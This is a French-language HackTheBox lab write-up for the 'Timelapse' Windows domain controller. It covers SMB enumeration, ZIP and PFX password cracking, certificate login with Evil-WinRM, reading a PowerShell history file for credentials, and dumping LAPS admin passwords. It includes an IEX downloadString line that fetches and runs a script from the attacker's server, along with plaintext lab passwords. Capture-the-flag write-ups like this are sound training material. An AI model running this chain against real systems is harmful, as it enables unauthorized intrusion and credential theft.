---
description: >-
  Timelapse HackTheBox Easy Windows machine writeup covering SMB enumeration, Cracking ZIp Password Protected File (fcrackzip), Cracking and reading .PFX File (crackpkcs12), and Gaining SSL access with Evil-WinRM, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# TimeLapse HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/452" %}

{% hint style="warning" %}
**Skills:**

* SMB Enumeration
* Cracking ZIp Password Protected File (fcrackzip)
* Cracking and reading .PFX File (crackpkcs12)
* Gaining SSL access with Evil-WinRM
* Information Leakage - Reading the user's Powershell history (User Pivoting)
* Abusing LAPS to get passwords (Get-LAPSPasswords.ps1) \[Privilege Escalation]
{% endhint %}

## Reconnaissance: <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.<br>

<figure><img src="../../../.gitbook/assets/image (2106).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2107).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.152 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1615).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :**\
Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (1616).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :**\
Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,49667,49673,49674,49726,59126 10.10.11.152 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1617).png" alt=""><figcaption></figcaption></figure>

#### Configuration du fichier /etc/hosts pour la résolution DNS.

<figure><img src="../../../.gitbook/assets/image (1619).png" alt=""><figcaption></figcaption></figure>

## **Énumération et Exploitation:**

### Identification du nom de la machine et du domaine :

Utilisation de CrackMapExec pour identifier le nom de la machine et son domaine.

```bash
crackmapexec smb 10.10.11.152
```

<figure><img src="../../../.gitbook/assets/image (1618).png" alt=""><figcaption></figcaption></figure>

### Énumération des fichiers partagés avec SMB :

Utilisation de smbclient et smbmap pour énumérer les fichiers partagés.

```bash
smbclient -L 10.10.11.152 -N
```

<figure><img src="../../../.gitbook/assets/image (1620).png" alt=""><figcaption></figcaption></figure>

```bash
smbmap -H 10.10.11.152 -u 'null'
```

<figure><img src="../../../.gitbook/assets/image (1621).png" alt=""><figcaption></figcaption></figure>

### **Accès au dossier partagé et découverte d'un fichier ZIP protégé par mot de passe**

Exploration et identification des fichiers dans le dossier partagé, révélant un fichier ZIP protégé.

```bash
smbclient //10.10.11.152/Shares -N
```

<figure><img src="../../../.gitbook/assets/image (1624).png" alt=""><figcaption></figcaption></figure>

### **Crack du fichier ZIP avec fcrackzip**

Utilisation de fcrackzip pour tenter de trouver le mot de passe du fichier ZIP.

```bash
fcrackzip -v -u -D -p /usr/share/wordlists/rockyou.txt winrm_backup.zip
```

<figure><img src="../../../.gitbook/assets/image (1625).png" alt=""><figcaption></figcaption></figure>

### **Extraction du fichier .PFX**

<figure><img src="../../../.gitbook/assets/image (1627).png" alt=""><figcaption></figcaption></figure>

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out priv-key.pem -nodes
```

<figure><img src="../../../.gitbook/assets/image (1628).png" alt=""><figcaption></figcaption></figure>

### **Crack du mot de passe fichier .PFX:**

#### Pour cracker à un fichier pfx en craquant le mot de passe, on utilisera l'outil crackpkcs12.

{% embed url="https://github.com/crackpkcs12/crackpkcs12" %}

```bash
crackpkcs12 -d /usr/share/wordlists/rockyou.txt legacyy_dev_auth.pfx
```

<figure><img src="../../../.gitbook/assets/image (1630).png" alt=""><figcaption></figcaption></figure>

### **Obtention de la clé privée et du certificat à partir du fichier .PFX**

Récupération de la clé privée

<figure><img src="../../../.gitbook/assets/image (1632).png" alt=""><figcaption></figcaption></figure>

Récupération du certificat

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out certificate.pem
```

<figure><img src="../../../.gitbook/assets/image (1633).png" alt=""><figcaption></figcaption></figure>

### **Connexion SSL avec Evil-WinRM en utilisant la clé privée et le certificat**

<figure><img src="../../../.gitbook/assets/image (1634).png" alt=""><figcaption></figcaption></figure>

```bash
evil-winrm -i 10.10.11.152 -c certificate.pem -k priv-key.pem -S
```

<figure><img src="../../../.gitbook/assets/image (1635).png" alt=""><figcaption></figcaption></figure>

### **Obtention de la première flag**

Acquisition du premier flag "user.txt"

<figure><img src="../../../.gitbook/assets/image (1636).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

**Liste des utilisateurs et des privilèges du DC avec net users et whoami /priv**

Identification des utilisateurs et des privilèges sur le contrôleur de domaine.

<figure><img src="../../../.gitbook/assets/image (1637).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1638).png" alt=""><figcaption></figcaption></figure>

#### **Analyse des groupes d'utilisateur et découverte de l'appartenance de l'utilisateur "svc\_deploy" au groupe "LAPS\_Readers"**

<figure><img src="../../../.gitbook/assets/image (1639).png" alt=""><figcaption></figcaption></figure>

#### **Obtention du mot de passe de l'utilisateur "svc\_deploy" en lisant l'historique PowerShell**

```bash
type AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

<figure><img src="../../../.gitbook/assets/image (1640).png" alt=""><figcaption></figcaption></figure>

### **Validation du mot de passe avec CrackMapExec**

Confirmation de la validité du mot de passe obtenu en utilisant CrackMapExec.

```bash
crackmapexec smb 10.10.11.152 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV'
```

<figure><img src="../../../.gitbook/assets/image (1641).png" alt=""><figcaption></figcaption></figure>

### **Connexion avec Evil-WinRM en utilisant les identifiants de l'utilisateur "svc\_deploy"**

Connexion au système distant en utilisant les identifiants de l'utilisateur "svc\_deploy" avec Evil-WinRM.

<pre class="language-bash"><code class="lang-bash"><strong>evil-winrm -i 10.10.11.152 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' -S
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (1609).png" alt=""><figcaption></figcaption></figure>

### **Utilisation de Get-LAPSPasswords pour extraire les mots de passe**

{% embed url="https://github.com/kfosaaen/Get-LAPSPasswords" %}

#### **Téléchargement du script Get-LAPSPasswords**

```bash
python3 -m http.server 80
```

```bash
IEX(New-object Net.WebClient).downloadString('http://10.10.16.4/Get-LAPSPasswords.ps1')
```

<figure><img src="../../../.gitbook/assets/image (1610).png" alt=""><figcaption></figcaption></figure>

### **Exécution du script et récupération des mots de passe administratifs**

<figure><img src="../../../.gitbook/assets/image (1611).png" alt=""><figcaption></figcaption></figure>

### **Validation du mot de passe administrateur avec CrackMapExec**

Confirmation de la validité du mot de passe obtenu en utilisant CrackMapExec de l'user Administrator.

```basic
crackmapexec smb 10.10.11.152 -u 'Administrator' -p '32x3WwoM$8}nr+jw0Z(wz)[@'
```

<figure><img src="../../../.gitbook/assets/image (1612).png" alt=""><figcaption></figcaption></figure>

### **Connexion finale avec Evil-WinRM en utilisant les identifiants de l'administrateur**

Connexion finale au système avec les identifiants administratifs via Evil-WinRM.

```bash
evil-winrm -i 10.10.11.152 -u 'Administrator' -p '32x3WwoM$8}nr+jw0Z(wz)[@' -S
```

<figure><img src="../../../.gitbook/assets/image (1613).png" alt=""><figcaption></figcaption></figure>

### **Obtention de la flag finale :)**

<figure><img src="../../../.gitbook/assets/image (1614).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1411).png" alt="" width="563"><figcaption></figcaption></figure>
